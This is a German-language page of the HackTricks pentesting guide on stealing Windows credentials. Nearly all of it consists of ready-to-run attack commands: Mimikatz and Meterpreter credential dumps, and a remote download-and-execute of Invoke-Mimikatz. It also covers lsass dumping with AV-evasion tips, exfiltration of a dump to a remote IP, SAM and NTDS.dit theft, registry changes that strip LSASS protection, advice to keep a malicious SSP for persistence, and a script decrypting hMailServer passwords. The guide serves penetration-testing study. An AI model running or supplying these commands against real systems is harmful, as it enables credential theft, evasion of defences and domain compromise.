# <span class="translation-source-anchor" id="stealing-windows-credentials"></span>Windows-Anmeldedaten stehlen

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="credentials-mimikatz"></span>Anmeldedaten mit Mimikatz

```bash
#Elevate Privileges to extract the credentials
privilege::debug #This should give am error if you are Admin, butif it does, check if the SeDebugPrivilege was removed from Admins
token::elevate
#Extract from lsass (memory)
sekurlsa::logonpasswords
#Extract from lsass (service)
lsadump::lsa /inject
#Extract from SAM
lsadump::sam
#One liner
mimikatz "privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam" "lsadump::cache" "sekurlsa::ekeys" "exit"
```

**Finde heraus, was Mimikatz sonst noch kann, auf** [**dieser Seite**](credentials-mimikatz.md).

### Invoke-Mimikatz

```bash
IEX (New-Object System.Net.Webclient).DownloadString('https://raw.githubusercontent.com/clymb3r/PowerShell/master/Invoke-Mimikatz/Invoke-Mimikatz.ps1')
Invoke-Mimikatz -DumpCreds #Dump creds from memory
Invoke-Mimikatz -Command '"privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam" "lsadump::cache" "sekurlsa::ekeys" "exit"'
```

[**Hier erfährst du mehr über mögliche Schutzmaßnahmen für Anmeldedaten.**](credentials-protections.md) **Diese Schutzmaßnahmen könnten Mimikatz daran hindern, einige Anmeldedaten auszulesen.**

## <span class="translation-source-anchor" id="credentials-with-meterpreter"></span>Anmeldedaten mit Meterpreter

Verwende das von mir entwickelte [**Credentials-Plugin**](https://github.com/carlospolop/MSF-Credentials) **, um** **im System des Opfers nach Passwörtern und Hashes zu suchen** .

```bash
#Credentials from SAM
post/windows/gather/smart_hashdump
hashdump

#Using kiwi module
load kiwi
creds_all
kiwi_cmd "privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam"

#Using Mimikatz module
load mimikatz
mimikatz_command -f "sekurlsa::logonpasswords"
mimikatz_command -f "lsadump::lsa /inject"
mimikatz_command -f "lsadump::sam"
```

## <span class="translation-source-anchor" id="bypassing-av"></span>AV umgehen

### Procdump + Mimikatz

Da **Procdump von** [**SysInternals** ](https://docs.microsoft.com/en-us/sysinternals/downloads/sysinternals-suite)**ein legitimes Microsoft-Tool ist**, wird es von Defender nicht erkannt.\
Mit diesem Tool kannst du **einen Dump des lsass-Prozesses erstellen**, **den Dump herunterladen** und **die** **Anmeldedaten lokal** aus dem Dump extrahieren.

Du kannst auch [SharpDump](https://github.com/GhostPack/SharpDump) verwenden.

```bash:Dump lsass
#Local
C:\procdump.exe -accepteula -ma lsass.exe lsass.dmp
#Remote, mount https://live.sysinternals.com which contains procdump.exe
net use Z: https://live.sysinternals.com
Z:\procdump.exe -accepteula -ma lsass.exe lsass.dmp
# Get it from webdav
\\live.sysinternals.com\tools\procdump.exe -accepteula -ma lsass.exe lsass.dmp
```

```c:Extract credentials from the dump
//Load the dump
mimikatz # sekurlsa::minidump lsass.dmp
//Extract credentials
mimikatz # sekurlsa::logonPasswords
```

Dieser Vorgang wird mit [SprayKatz](https://github.com/aas-n/spraykatz) automatisch ausgeführt: `./spraykatz.py -u H4x0r -p L0c4L4dm1n -t 192.168.1.0/24`

**Hinweis**: Einige **AV-Programme** **erkennen** die Verwendung von **procdump.exe zum Erstellen eines Dumps von lsass.exe** als **schädlich** , weil sie die Zeichenfolge **"procdump.exe" und "lsass.exe"** **erkennen**. Daher ist es **unauffälliger** , die **PID** von lsass.exe als **Argument** zu übergeben, statt den Prozessnamen zu **übergeben** an procdump zu übergeben, **anstatt** den **Namen lsass.exe.**

### <span class="translation-source-anchor" id="dumping-lsass-with-comsvcsdll"></span>lsass mit **comsvcs.dll** auslesen

Eine DLL namens **comsvcs.dll** , die sich in `C:\Windows\System32` befindet, ist dafür zuständig, bei einem Absturz **Prozessspeicher-Dumps zu erstellen** . Diese DLL enthält eine **Funktion** namens **`MiniDumpW`**, die mit `rundll32.exe` aufgerufen werden soll.\
Die ersten beiden Argumente sind irrelevant; das dritte Argument ist jedoch in drei Komponenten unterteilt. Die Prozess-ID des Prozesses, von dem ein Dump erstellt werden soll, bildet die erste Komponente, der Speicherort der Dump-Datei die zweite, und die dritte Komponente muss genau das Wort **full** sein. Es gibt keine anderen Optionen.\
Nach dem Parsen dieser drei Komponenten erstellt die DLL die Dump-Datei und überträgt den Speicher des angegebenen Prozesses in diese Datei.\
Mit **comsvcs.dll** lässt sich der lsass-Prozess auslesen, sodass procdump nicht hochgeladen und ausgeführt werden muss. Diese Methode wird ausführlich unter [https://en.hackndo.com/remote-lsass-dump-passwords/](https://en.hackndo.com/remote-lsass-dump-passwords) beschrieben.<sup>[[9]](#references)</sup>

Zur Ausführung wird der folgende Befehl verwendet:

```bash
rundll32.exe C:\Windows\System32\comsvcs.dll MiniDump <lsass pid> lsass.dmp full
```

**Du kannst diesen Prozess automatisieren mit** [**lssasy**](https://github.com/Hackndo/lsassy).

**Aufruf über Ordinal:** `rundll32.exe` kann denselben Export aus `comsvcs.dll` wie `#+000024` aufrufen, statt `MiniDump` anzugeben. Im beschriebenen Fall ermittelten `tasklist` und `find` die LSASS-PID. Dadurch ändert sich die Befehlszeile, nicht aber der für den LSASS-Dump erforderliche Zugriff. Die Ausgabedatei muss keine `.dmp`-Erweiterung haben.<sup>[[19]](#references)</sup>

```cmd
rundll32.exe C:\Windows\System32\comsvcs.dll,#+000024 <lsass_pid> C:\Windows\Temp\lsass.dmp full
```

### <span class="translation-source-anchor" id="dumping-lsass-with-task-manager"></span>**LSASS mit dem Task-Manager sichern**

1. Klicken Sie mit der rechten Maustaste auf die Taskleiste und anschließend auf „Task-Manager“.
2. Klicken Sie auf „Weitere Details“.
3. Suchen Sie auf der Registerkarte „Prozesse“ nach dem Prozess „Lokaler Sicherheitsautoritätsprozess“.
4. Klicken Sie mit der rechten Maustaste auf den Prozess „Lokaler Sicherheitsautoritätsprozess“ und anschließend auf „Dumpdatei erstellen“.

### <span class="translation-source-anchor" id="dumping-lsass-with-procdump"></span>LSASS mit procdump sichern

[Procdump](https://docs.microsoft.com/en-us/sysinternals/downloads/procdump) ist eine von Microsoft signierte Binärdatei und Teil der [Sysinternals](https://docs.microsoft.com/en-us/sysinternals/)-Suite.

Ein bereits vorhandener vollständiger Systemabsturz-Dump oder eine komprimierte Kopie in einem zugänglichen Benutzerordner kann Anmeldedaten für eine Offline-Analyse enthalten. Dateinamen wie `MEMORY.DMP` und `MEMORY.7z` sind lediglich Hinweise für die Prüfung: Verifizieren Sie Herkunft und Zugriff, und gehen Sie nicht davon aus, dass sie verwendbare oder aktuelle Anmeldedaten enthalten.

```
Get-Process -Name LSASS
.\procdump.exe -ma 608 lsass.dmp
```

## <span class="translation-source-anchor" id="offline-credential-extraction-from-vm-snapshots"></span>Offline-Extraktion von Anmeldedaten aus VM-Snapshots

Ein lesbares VM-Backup kann ein gespeichertes **Speicherabbild des Gastsystems** enthalten, auch ohne Zugriff auf das laufende Gastsystem oder LSASS. Identifizieren Sie bei VMware die Snapshot-Metadaten `.vmsn` und, sofern vorhanden, die zugehörige Datei `.vmem`; verwechseln Sie keine der beiden mit einem `.vmdk`-Festplattenabbild. `VMkatz` verarbeitet Snapshots oder Eingaben aus VM-Verzeichnissen und kann [Anmeldedaten von Windows-Anmeldesitzungen](credentials-mimikatz.md) wie Hashes und Tickets aus dem Gastspeicher wiederherstellen. Außerdem kann es virtuelle Festplatten auf SAM-/LSA-Daten untersuchen. Voraussetzung ist der Zugriff auf die Backup-Dateien, nicht auf Debug-Rechte für die laufende VM.<sup>[[17]](#references)[[18]](#references)</sup>

```bash
vmkatz snapshot.vmsn
vmkatz --disk disk.vmdk snapshot.vmsn   # Resolve paged-out data when a disk is available
vmkatz /path/to/vm-directory/          # Discover supported VM files
```

Im Beispiel unter Checkpoint wurde ein NT-Hash des **lokalen** Administrators aus einem eigenständigen VM-Snapshot wiederhergestellt. Eine Authentifizierung bei der Domäne war erst möglich, nachdem die separate Wiederverwendung des Passworts bestätigt worden war; ein lokaler Hash aus einem Backup ist nicht automatisch eine Domänenanmeldeinformation. Auf einem Host mit begrenztem Arbeitsspeicher kann VMkatz Seiten schrittweise scannen und freigeben. Dennoch kann es sinnvoller sein, den Snapshot auf einen leistungsfähigeren Analysehost zu kopieren.<sup>[[17]](#references)[[18]](#references)</sup>

## <span class="translation-source-anchor" id="dumpin-lsass-with-pplblade"></span>LSASS mit PPLBlade sichern

[**PPLBlade**](https://github.com/tastypepperoni/PPLBlade) ist ein Tool zum Sichern geschützter Prozesse, das Speicherabbilder verschleiern und auf entfernte Workstations übertragen kann, ohne sie auf dem Datenträger abzulegen.

**Wichtige Funktionen**:

1. Umgehen des PPL-Schutzes
2. Verschleierung von Speicherabbilddateien, um signaturbasierte Erkennungsmechanismen von Defender zu umgehen
3. Speicherabbild mit den Upload-Methoden RAW und SMB hochladen, ohne es auf der Festplatte abzulegen (dateiloser Dump)

```bash
PPLBlade.exe --mode dump --name lsass.exe --handle procexp --obfuscate --dumpmode network --network raw --ip 192.168.1.17 --port 1234
```

## <span class="translation-source-anchor" id="lalsdumper--ssp-based-lsass-dumping-without-minidumpwritedump"></span>LalsDumper – SSP-basiertes LSASS-Dumping ohne MiniDumpWriteDump

Ink Dragon setzt einen dreistufigen Dumper namens **LalsDumper** ein, der `MiniDumpWriteDump` nie aufruft, sodass EDR-Hooks für diese API nicht ausgelöst werden:<sup>[[3]](#references)</sup>

1. **Stage-1-Loader (`lals.exe`)** – durchsucht `fdp.dll` nach einem Platzhalter aus 32 kleinen `d`-Zeichen, überschreibt ihn mit dem absoluten Pfad zu `rtu.txt`, speichert die gepatchte DLL als `nfdp.dll` und ruft `AddSecurityPackageA("nfdp","fdp")` auf. Dadurch wird **LSASS** gezwungen, die schädliche DLL als neuen Security Support Provider (SSP) zu laden.
2. **Stage 2 innerhalb von LSASS** – wenn LSASS `nfdp.dll` lädt, liest die DLL `rtu.txt`, XOR-verknüpft jedes Byte mit `0x20` und bildet das dekodierte Blob im Arbeitsspeicher ab, bevor die Ausführung übergeben wird.
3. **Stage-3-Dumper** – die eingeblendete Nutzlast implementiert die MiniDump-Logik mithilfe von **direkten Systemaufrufen** neu, die anhand gehashter API-Namen aufgelöst werden (`seed = 0xCD7815D6; h ^= (ch + ror32(h,8))`). Ein dedizierter Export namens `Tom` öffnet `%TEMP%\<pid>.ddt`, schreibt einen komprimierten LSASS-Dump in die Datei und schließt den Handle, sodass die Exfiltration später erfolgen kann.

Hinweise für die Untersuchung:

* Belasse `lals.exe`, `fdp.dll`, `nfdp.dll` und `rtu.txt` im selben Verzeichnis. Stage 1 ersetzt den fest codierten Platzhalter durch den absoluten Pfad zu `rtu.txt`; wenn die Dateien getrennt werden, wird die Kette unterbrochen.
* Die Registrierung erfolgt, indem `nfdp` an `HKLM\SYSTEM\CurrentControlSet\Control\Lsa\Security Packages` angehängt wird. Du kannst diesen Wert selbst setzen, damit LSASS den SSP bei jedem Start erneut lädt.
* `%TEMP%\*.ddt`-Dateien sind komprimierte Dumps. Dekomprimiere sie lokal und übergib sie anschließend Mimikatz/Volatility zur Extraktion von Anmeldedaten.
* Zum Ausführen von `lals.exe` sind Administratorrechte bzw. SeTcb-Rechte erforderlich, damit `AddSecurityPackageA` erfolgreich ist. Sobald der Aufruf zurückkehrt, lädt LSASS transparent den manipulierten SSP und führt Stage 2 aus.
* Das Entfernen der DLL von der Festplatte entfernt sie nicht aus LSASS. Lösche entweder den Registrierungseintrag und starte LSASS neu (Neustart) oder belasse ihn für dauerhafte Persistenz.

## CrackMapExec

### <span class="translation-source-anchor" id="dump-sam-hashes"></span>SAM-Hashes auslesen

```
cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --sam
```

### <span class="translation-source-anchor" id="dump-lsa-secrets"></span>LSA-Geheimnisse auslesen

```
cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --lsa
```

### <span class="translation-source-anchor" id="dump-the-ntdsdit-from-target-dc"></span>Die NTDS.dit-Datei vom Ziel-DC auslesen

```
cme smb 192.168.1.100 -u UserNAme -p 'PASSWORDHERE' --ntds
#~ cme smb 192.168.1.100 -u UserNAme -p 'PASSWORDHERE' --ntds vss
```

### <span class="translation-source-anchor" id="dump-the-ntdsdit-password-history-from-target-dc"></span>Den Kennwortverlauf aus der NTDS.dit-Datei des Ziel-DC auslesen

```
#~ cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --ntds-history
```

### <span class="translation-source-anchor" id="show-the-pwdlastset-attribute-for-each-ntdsdit-account"></span>Das Attribut pwdLastSet für jedes NTDS.dit-Konto anzeigen

```
#~ cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --ntds-pwdLastSet
```

## <span class="translation-source-anchor" id="stealing-sam--system"></span>SAM und SYSTEM stehlen

Diese Dateien sollten sich in **befinden** _C:\windows\system32\config\SAM_ und _C:\windows\system32\config\SYSTEM._ Aber **du kannst sie nicht einfach auf gewöhnliche Weise kopieren** , weil sie geschützt sind.

### <span class="translation-source-anchor" id="from-registry"></span>Aus der Registrierung

Am einfachsten stiehlst du diese Dateien, indem du eine Kopie aus der Registrierung erstellst:

```
reg save HKLM\sam sam
reg save HKLM\system system
reg save HKLM\security security
```

**Lade** diese Dateien auf deinen Kali-Rechner herunter und **extrahiere die Hashes** mit:

```
samdump2 SYSTEM SAM
impacket-secretsdump -sam sam -security security -system system LOCAL
```

### <span class="translation-source-anchor" id="volume-shadow-copy"></span>Volumeschattenkopie

Mit diesem Dienst kannst du Kopien geschützter Dateien erstellen. Dazu benötigst du Administratorrechte.

Einen anderen Ablauf mit bereits freigegebenen Snapshots auf einer lesbaren Netzwerkfreigabe findest du unter [SMB-Vorgängerversionen](../../network-services-pentesting/pentesting-smb/#read-previous-versions-exposed-by-a-share).

#### <span class="translation-source-anchor" id="using-vssadmin"></span>Mit vssadmin

Die Binärdatei vssadmin ist nur in Windows-Server-Versionen verfügbar.

```bash
vssadmin create shadow /for=C:
#Copy SAM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\system32\config\SAM C:\Extracted\SAM
#Copy SYSTEM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\system32\config\SYSTEM C:\Extracted\SYSTEM
#Copy ntds.dit
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\ntds\ntds.dit C:\Extracted\ntds.dit

# You can also create a symlink to the shadow copy and access it
mklink /d c:\shadowcopy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\
```

Dasselbe kannst du aber auch mit **PowerShell** erledigen. Hier ein Beispiel dafür, **wie du die SAM-Datei kopierst** (verwendet wird die Festplatte „C:“, gespeichert wird sie unter C:\users\Public). Du kannst damit aber jede geschützte Datei kopieren:

```bash
$service=(Get-Service -name VSS)
if($service.Status -ne "Running"){$notrunning=1;$service.Start()}
$id=(gwmi -list win32_shadowcopy).Create("C:\","ClientAccessible").ShadowID
$volume=(gwmi win32_shadowcopy -filter "ID='$id'")
cmd /c copy "$($volume.DeviceObject)\windows\system32\config\sam" C:\Users\Public
cmd /c copy "$($volume.DeviceObject)\windows\system32\config\system" C:\Users\Public
cmd /c copy "$($volume.DeviceObject)\windows\ntds\ntds.dit" C:\Users\Public
$volume.Delete();if($notrunning -eq 1){$service.Stop()}
```

Code aus dem Buch: [https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html](https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html)<sup>[[7]](#references)</sup>

### Invoke-NinjaCopy

Schließlich kannst du auch das [**PowerShell-Skript Invoke-NinjaCopy**](https://github.com/PowerShellMafia/PowerSploit/blob/master/Exfiltration/Invoke-NinjaCopy.ps1) verwenden, um eine Kopie von SAM, SYSTEM und ntds.dit zu erstellen.

```bash
Invoke-NinjaCopy.ps1 -Path "C:\Windows\System32\config\sam" -LocalDestination "c:\copy_of_local_sam"
```

## <span class="translation-source-anchor" id="active-directory-credentials---ntdsdit"></span>**Active-Directory-Anmeldedaten – NTDS.dit**

Die Datei **NTDS.dit** gilt als Herzstück von **Active Directory** und enthält wichtige Daten zu Benutzerobjekten, Gruppen und deren Mitgliedschaften. Hier werden die **Passwort-Hashes** der Domänenbenutzer gespeichert. Bei dieser Datei handelt es sich um eine Datenbank der **Extensible Storage Engine (ESE)** . Sie befindet sich unter **_%SystemRoom%/NTDS/ntds.dit_**.

Diese Datenbank enthält drei zentrale Tabellen:

- **Datentabelle**: In dieser Tabelle werden Details zu Objekten wie Benutzern und Gruppen gespeichert.
- **Verknüpfungstabelle**: Sie erfasst Beziehungen, beispielsweise Gruppenmitgliedschaften.
- **SD-Tabelle**: Hier werden die **Sicherheitsdeskriptoren** für jedes Objekt gespeichert, die die Sicherheit und Zugriffskontrolle für die gespeicherten Objekte gewährleisten.

Christoffer Anderssons Forschung zur Datenbankschicht dokumentiert diese Tabellen und ihr versionsspezifisches Verhalten ausführlicher.<sup>[[8]](#references)</sup>

Windows verwendet _Ntdsa.dll_ , um mit dieser Datei zu interagieren; verwendet wird sie von _lsass.exe_. Ein **Teil** der Datei **NTDS.dit** kann sich dann **im Arbeitsspeicher von `lsass`** befinden (wahrscheinlich findest du dort die zuletzt abgerufenen Daten, da die Verwendung eines **Cache** die Leistung verbessert).

#### <span class="translation-source-anchor" id="decrypting-the-hashes-inside-ntdsdit"></span>Entschlüsseln der Hashes in NTDS.dit

Der Hash wird dreimal verschlüsselt:

1. Entschlüssele den Passwortverschlüsselungsschlüssel (**PEK**) mit dem **BOOTKEY** und **RC4**.
2. Entschlüsseln Sie den **Hash** mit **PEK** und **RC4**.
3. Entschlüsseln Sie den **Hash** mit **DES**.

Der **PEK** hat auf jedem Domänencontroller den **gleichen Wert**, ist aber in **NTDS.dit** mit dem domänencontrollerspezifischen **verschlüsselt** **BOOTKEY** aus der **SYSTEM** -Struktur dieses Domänencontrollers Zum Extrahieren von Anmeldeinformationen benötigen Sie daher sowohl **NTDS.dit** als auch **SYSTEM** (`C:\Windows\System32\config\SYSTEM`).

Eine separate [Technik zur Umleitung der Kernel-Handle-Tabelle](../../binary-exploitation/windows-kernel-exploitation/file-handle-table-object-redirection.md) kann ein bereits geöffnetes NTDS-Dateiobjekt ohne VSS kopieren, erfordert jedoch eine beliebige Kernel-Lese-/Schreibprimitive auf dem Domänencontroller.<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="copying-ntdsdit-using-ntdsutil"></span>NTDS.dit mit Ntdsutil kopieren

Seit Windows Server 2008 verfügbar.

```bash
ntdsutil "ac i ntds" "ifm" "create full c:\copy-ntds" quit quit
```

Sie können auch den Trick mit der [**Volumeschattenkopie**](#stealing-sam-and-system) verwenden, um die Datei **ntds.dit** zu kopieren. Denken Sie daran, dass Sie auch eine Kopie der **SYSTEM-Datei** benötigen (diese können Sie ebenfalls [**aus der Registrierung auslesen oder mit dem Trick der Volumeschattenkopie kopieren**](#stealing-sam-and-system)).

### <span class="translation-source-anchor" id="extracting-hashes-from-ntdsdit"></span>**Hashes aus NTDS.dit extrahieren**

Sobald Sie die Dateien **NTDS.dit** und **SYSTEM** **beschafft** haben, können Sie Tools wie _secretsdump.py_ verwenden, um **die Hashes zu extrahieren**:

```bash
secretsdump.py LOCAL -ntds ntds.dit -system SYSTEM -outputfile credentials.txt
```

Sie können sie auch mit einem gültigen Domänenadministratorkonto **automatisch extrahieren** :

```
secretsdump.py -just-dc-ntlm <DOMAIN>/<USER>@<DOMAIN_CONTROLLER>
```

Bei **großen NTDS.dit-Dateien** wird empfohlen, sie mit [gosecretsdump](https://github.com/c-sto/gosecretsdump) zu extrahieren.

Schließlich können Sie auch das **Metasploit-Modul** _post/windows/gather/credentials/domain_hashdump_ oder **mimikatz** `lsadump::lsa /inject` verwenden.

### <span class="translation-source-anchor" id="extracting-domain-objects-from-ntdsdit-to-an-sqlite-database"></span>**Domänenobjekte aus NTDS.dit in eine SQLite-Datenbank extrahieren**

NTDS-Objekte lassen sich mit [ntdsdotsqlite](https://github.com/almandin/ntdsdotsqlite) in eine SQLite-Datenbank extrahieren. Dabei werden nicht nur Geheimnisse extrahiert, sondern auch die vollständigen Objekte und ihre Attribute, um weitere Informationen zu extrahieren, wenn die rohe NTDS.dit-Datei bereits abgerufen wurde.

```
ntdsdotsqlite ntds.dit -o ntds.sqlite --system SYSTEM.hive
```

Die `SYSTEM`-Struktur ist optional, ermöglicht aber die Entschlüsselung von Geheimnissen (NT- und LM-Hashes, ergänzende Anmeldeinformationen wie Klartextpasswörter, Kerberos- oder Vertrauensschlüssel sowie NT- und LM-Passwortverläufe). Zusätzlich zu weiteren Informationen werden folgende Daten extrahiert: Benutzer- und Computerkonten mit ihren Hashes, UAC-Flags, Zeitstempel der letzten Anmeldung und Passwortänderung, Kontobeschreibungen, Namen, UPN, SPN, Gruppen und rekursive Mitgliedschaften, der Organisationsstrukturbaum und Mitgliedschaften, vertrauenswürdige Domänen mit Vertrauensart, Richtung und Attributen ...

## Lazagne

Laden Sie die Binärdatei [hier](https://github.com/AlessandroZ/LaZagne/releases) herunter. Mit dieser Binärdatei können Sie Anmeldeinformationen aus verschiedenen Softwareprogrammen extrahieren.

```
lazagne.exe all
```

## <span class="translation-source-anchor" id="other-tools-for-extracting-credentials-from-sam-and-lsass"></span>Weitere Tools zum Extrahieren von Anmeldeinformationen aus SAM und LSASS

### Windows Credentials Editor (WCE)

Mit diesem Tool lassen sich Zugangsdaten aus dem Arbeitsspeicher auslesen. Herunterladen von: [http://www.ampliasecurity.com/research/windows-credentials-editor/](https://www.ampliasecurity.com/research/windows-credentials-editor/)

### fgdump

Zugangsdaten aus der SAM-Datei auslesen

```
You can find this binary inside Kali, just do: locate fgdump.exe
fgdump.exe
```

### PwDump

Zugangsdaten aus der SAM-Datei auslesen

```
You can find this binary inside Kali, just do: locate pwdump.exe
PwDump.exe -o outpwdump -x 127.0.0.1
type outpwdump
```

### PwDump7

Laden Sie es von [ http://www.tarasco.org/security/pwdump_7](http://www.tarasco.org/security/pwdump_7) herunter, **führen Sie es aus** , und die Passwörter werden ausgelesen.

## <span class="translation-source-anchor" id="mining-idle-rdp-sessions-and-weakening-security-controls"></span>Inaktive RDP-Sitzungen ausspähen und Sicherheitsmaßnahmen schwächen

Ink Dragons FinalDraft-RAT enthält einen Tasker namens `DumpRDPHistory`, dessen Techniken für jedes Red Team nützlich sind:<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="dumprdphistory-style-telemetry-collection"></span>Telemetrieerfassung im Stil von DumpRDPHistory

* **Ausgehende RDP-Ziele** – alle Benutzer-Hives unter `HKU\<SID>\SOFTWARE\Microsoft\Terminal Server Client\Servers\*` auswerten. Jeder Unterschlüssel speichert den Servernamen, `UsernameHint` und den Zeitpunkt der letzten Änderung. Die Logik von FinalDraft lässt sich mit PowerShell nachbilden:

  ```powershell
  Get-ChildItem HKU:\ | Where-Object { $_.Name -match "S-1-5-21" } | ForEach-Object {
      Get-ChildItem "${_.Name}\SOFTWARE\Microsoft\Terminal Server Client\Servers" -ErrorAction SilentlyContinue |
        ForEach-Object {
            $server = Split-Path $_.Name -Leaf
            $user = (Get-ItemProperty $_.Name).UsernameHint
            "OUT:$server:$user:$((Get-Item $_.Name).LastWriteTime)"
        }
  }
  ```

* **Eingehende RDP-Nachweise** – das Protokoll `Microsoft-Windows-TerminalServices-LocalSessionManager/Operational` nach den Ereignis-IDs **21** (erfolgreiche Anmeldung) und **25** (Verbindungsabbruch) abfragen, um zu ermitteln, wer den Rechner verwaltet hat:

  ```powershell
  Get-WinEvent -LogName "Microsoft-Windows-TerminalServices-LocalSessionManager/Operational" \
    | Where-Object { $_.Id -in 21,25 } \
    | Select-Object TimeCreated,@{n='User';e={$_.Properties[1].Value}},@{n='IP';e={$_.Properties[2].Value}}
  ```

Sobald Sie wissen, welcher Domänenadministrator regelmäßig eine Verbindung herstellt, dumpen Sie LSASS (mit LalsDumper/Mimikatz), solange seine **getrennte** Sitzung noch besteht. CredSSP mit NTLM-Fallback hinterlässt den Verifier und die Token des Administrators in LSASS. Diese lassen sich anschließend über SMB/WinRM wiederverwenden, um `NTDS.dit` zu erlangen oder Persistenz auf Domänencontrollern einzurichten.

### <span class="translation-source-anchor" id="registry-downgrades-targeted-by-finaldraft"></span>Von FinalDraft angestrebte Änderungen an der Registrierung

Dieselbe Implantatsoftware manipuliert außerdem mehrere Registrierungsschlüssel, um den Diebstahl von Zugangsdaten zu erleichtern:<sup>[[3]](#references)</sup>

```cmd
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v DisableRestrictedAdmin /t REG_DWORD /d 1 /f
reg add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v DSRMAdminLogonBehavior /t REG_DWORD /d 2 /f
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v RunAsPPL /t REG_DWORD /d 0 /f
```

* `DisableRestrictedAdmin=1` deaktiviert Restricted Admin für eingehende RDP-Verbindungen; dadurch wird **nicht** Pass-the-Hash in diesem Modus ermöglicht. Der Wert `0` erlaubt Restricted Admin auf dem Zielsystem. Der Client muss jedoch `/RestrictedAdmin` anfordern oder eine Richtlinie verwenden, die Restricted Admin vorschreibt.<sup>[[14]](#references)</sup> Ein Hash allein gewährt keine Administratorrechte auf einem Remotesystem; siehe [Voraussetzungen für die RDP-Authentifizierung](../../network-services-pentesting/pentesting-rdp.md).<sup>[[15]](#references)</sup>
* `LocalAccountTokenFilterPolicy=1` deaktiviert die UAC-Tokenfilterung, sodass lokale Administratoren uneingeschränkte Token über das Netzwerk erhalten.
* `DSRMAdminLogonBehavior=2` ermöglicht dem DSRM-Administrator die Anmeldung, während der DC online ist, und verschafft Angreifern damit ein weiteres integriertes Konto mit hohen Berechtigungen.
* `RunAsPPL=0` entfernt den PPL-Schutz von LSASS und macht den Speicherzugriff für Dump-Tools wie LalsDumper trivial.

## <span class="translation-source-anchor" id="hmailserver-configuration-credentials-post-compromise"></span>Konfigurationszugangsdaten des hMailServer (nach der Kompromittierung)

Prüfen Sie je nach Installationslayout die konkreten Konfigurationsdateien `C:\Program Files\hMailServer\Bin\hMailServer.ini`, `C:\Program Files (x86)\hMailServer\Bin\hMailServer.ini` und `C:\ProgramData\hMailServer\hMailServer.ini`. Ein lesbarer, nicht leerer Wert `[Security] AdministratorPassword=` ist ein Hash des hMailServer-Administratorkennworts und kein Hinweis auf ein Windows-Administratorkennwort. Wird diese Zugangsinformation wiederhergestellt, setzt ein Wechsel zu einem Windows-Konto eine unabhängig bestätigte Wiederverwendung des Passworts und entsprechende Anmelderechte voraus.

Bei Installationen mit einer SQL-CE-Datenbank schützt der separate Wert `[Database] Password=` in der INI-Datei die Datenbank. Bei älteren Installationen ist dieser Wert mit Blowfish, dem statischen Schlüssel `THIS_KEY_IS_NOT_SECRET` und Byte-Reihenfolge-Vertauschungen bei 4-Byte-Wörtern verschlüsselt. Verwenden Sie den Hex-String aus der INI-Datei mit diesem Python-Snippet:<sup>[[2]](#references)</sup>

Prüfen Sie zunächst, ob das aktuelle Konto **sowohl** die INI-Datei als auch die zugehörige SQL-CE-Datenbank `.sdf` lesen kann. Das INI-Passwort schützt die Datenbank; es ist von den darin gespeicherten Hashes der Postfachkonten getrennt. Untersuchen oder aktualisieren Sie eine **Kopie** einer verwendeten Datenbank, niemals die aktive Datei.

```python
from Crypto.Cipher import Blowfish
import binascii

def swap4(data):
    return b"".join(data[i:i+4][::-1] for i in range(0, len(data), 4))
enc_hex = "HEX_FROM_HMAILSERVER_INI"
enc = binascii.unhexlify(enc_hex)
key = b"THIS_KEY_IS_NOT_SECRET"
plain = swap4(Blowfish.new(key, Blowfish.MODE_ECB).decrypt(swap4(enc))).rstrip(b"\x00")
print(plain.decode())
```

Kopieren Sie mit dem Klartextpasswort die SQL-CE-Datenbank, um Dateisperren zu vermeiden, laden Sie den 32-Bit-Provider und führen Sie bei Bedarf ein Upgrade durch, bevor Sie die Hashes abfragen:

```powershell
Copy-Item "C:\Program Files (x86)\hMailServer\Database\hMailServer.sdf" C:\Windows\Temp\
Add-Type -Path "C:\Program Files (x86)\Microsoft SQL Server Compact Edition\v4.0\Desktop\System.Data.SqlServerCe.dll"
$engine = New-Object System.Data.SqlServerCe.SqlCeEngine("Data Source=C:\Windows\Temp\hMailServer.sdf;Password=[DBPASS]")
$engine.Upgrade("Data Source=C:\Windows\Temp\hMailServerUpgraded.sdf")
$conn = New-Object System.Data.SqlServerCe.SqlCeConnection("Data Source=C:\Windows\Temp\hMailServerUpgraded.sdf;Password=[DBPASS]"); $conn.Open()
$cmd = $conn.CreateCommand(); $cmd.CommandText = "SELECT accountaddress,accountpassword FROM hm_accounts"; $cmd.ExecuteReader()
```

Die Spalte `accountpassword` verwendet das hMailServer-Hashformat (Hashcat-Modus `1421`). Ein geknacktes Postfachpasswort ermöglicht nur dann den Wechsel zu einem Windows-Benutzerkonto, wenn dasselbe Passwort auch für ein lokales Konto oder ein Domänenkonto verwendet wird und dieses Konto über die erforderlichen Rechte für die Remoteanmeldung verfügt.

## <span class="translation-source-anchor" id="lsa-logon-callback-interception-lsaaplogonuserex2"></span>Abfangen von LSA-Anmelderückrufen (LsaApLogonUserEx2)

